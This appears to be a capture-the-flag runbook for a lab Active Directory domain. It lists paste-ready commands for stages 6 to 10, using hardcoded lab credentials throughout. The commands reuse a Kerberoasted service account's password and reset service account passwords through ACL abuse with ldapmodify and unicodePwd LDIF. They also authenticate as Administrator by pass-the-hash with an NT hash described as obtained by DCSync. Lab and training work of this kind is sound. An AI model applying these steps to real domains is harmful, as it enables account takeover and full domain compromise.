# PC-SRV01 Flag Runbook (Stages 6–10)

Paste these blocks on **`domain-user@pc-srv01`** (the session you get in Stage 5).
Every tool used here is preinstalled on the host: `smbclient`, `ldapmodify`, `iconv`, `base64`.

Flags 1–5 come from earlier hosts and are not covered here:
`flag1`/`flag2` = D-SRV01, `flag3`/`flag4` = I-SRV01, `flag5` = PC-SRV01 (`/home/domain-user/flag5.txt`).

---

## Flag 6 — Domain recon (SYSVOL / netlogon)

```bash
smbclient //10.77.114.10/netlogon -U 'domain-user%OblivionMember#2026' -c 'get flag6.txt /tmp/flag6.txt; exit'
cat /tmp/flag6.txt
```

## Flag 7 — Kerberoasted svc-sql

```bash
smbclient //10.77.114.10/sql-backup -U 'svc-sql%Winter2025!' -c 'get flag7.txt /tmp/flag7.txt; exit'
cat /tmp/flag7.txt
```

## Flag 8 — ACL abuse: Helpdesk-L1 → svc-backup-agent

```bash
NEWPW='OblivionNewBackup#2026'
B64=$(printf '"%s"' "$NEWPW" | iconv -f utf-8 -t utf-16le | base64 -w0)
printf 'dn: CN=svc-backup-agent,OU=ServiceAccounts,DC=oblivion,DC=local\nchangetype: modify\nreplace: unicodePwd\nunicodePwd:: %s\n' "$B64" > /tmp/pw8.ldif
ldapmodify -H ldap://10.77.114.10 -D 'domain-user@oblivion.local' -w 'OblivionMember#2026' -f /tmp/pw8.ldif
smbclient //10.77.114.10/backup -U 'svc-backup-agent%OblivionNewBackup#2026' -c 'get flag8.txt /tmp/flag8.txt; exit'
cat /tmp/flag8.txt
```

## Flag 9 — ACL abuse: SQL-Admins → svc-dcsync-agent

```bash
NEWPW='OblivionNewDCSync#2026'
B64=$(printf '"%s"' "$NEWPW" | iconv -f utf-8 -t utf-16le | base64 -w0)
printf 'dn: CN=svc-dcsync-agent,OU=Tier0,DC=oblivion,DC=local\nchangetype: modify\nreplace: unicodePwd\nunicodePwd:: %s\n' "$B64" > /tmp/pw9.ldif
ldapmodify -H ldap://10.77.114.10 -D 'svc-sql@oblivion.local' -w 'Winter2025!' -f /tmp/pw9.ldif
smbclient //10.77.114.10/tier0-staging -U 'svc-dcsync-agent%OblivionNewDCSync#2026' -c 'get flag9.txt /tmp/flag9.txt; exit'
cat /tmp/flag9.txt
```

## Flag 10 — DCSync → Pass-the-Hash Administrator

The hash below is Administrator's NT hash as extracted via DRSUAPI replication with
`svc-dcsync-agent` (the extraction itself is implemented in `scripts/range-verifier.py`).

```bash
smbclient //10.77.114.10/admin$ -U 'Administrator' --pw-nt-hash 8d75e06775e042b1c944d2dc018f12ad -c 'get flag10.txt /tmp/flag10.txt; exit'
cat /tmp/flag10.txt
```

## Cleanup

```bash
rm -f /tmp/flag*.txt /tmp/pw*.ldif
```

---

## Optional extras (enumeration practice)

```bash
# Users, groups, structure
ldapsearch -x -H ldap://10.77.114.10 -D domain-user@oblivion.local -w 'OblivionMember#2026' -b DC=oblivion,DC=local '(objectClass=user)' sAMAccountName servicePrincipalName userAccountControl description

# Shares visible to domain-user
smbclient -L //10.77.114.10 -U 'domain-user%OblivionMember#2026'
```
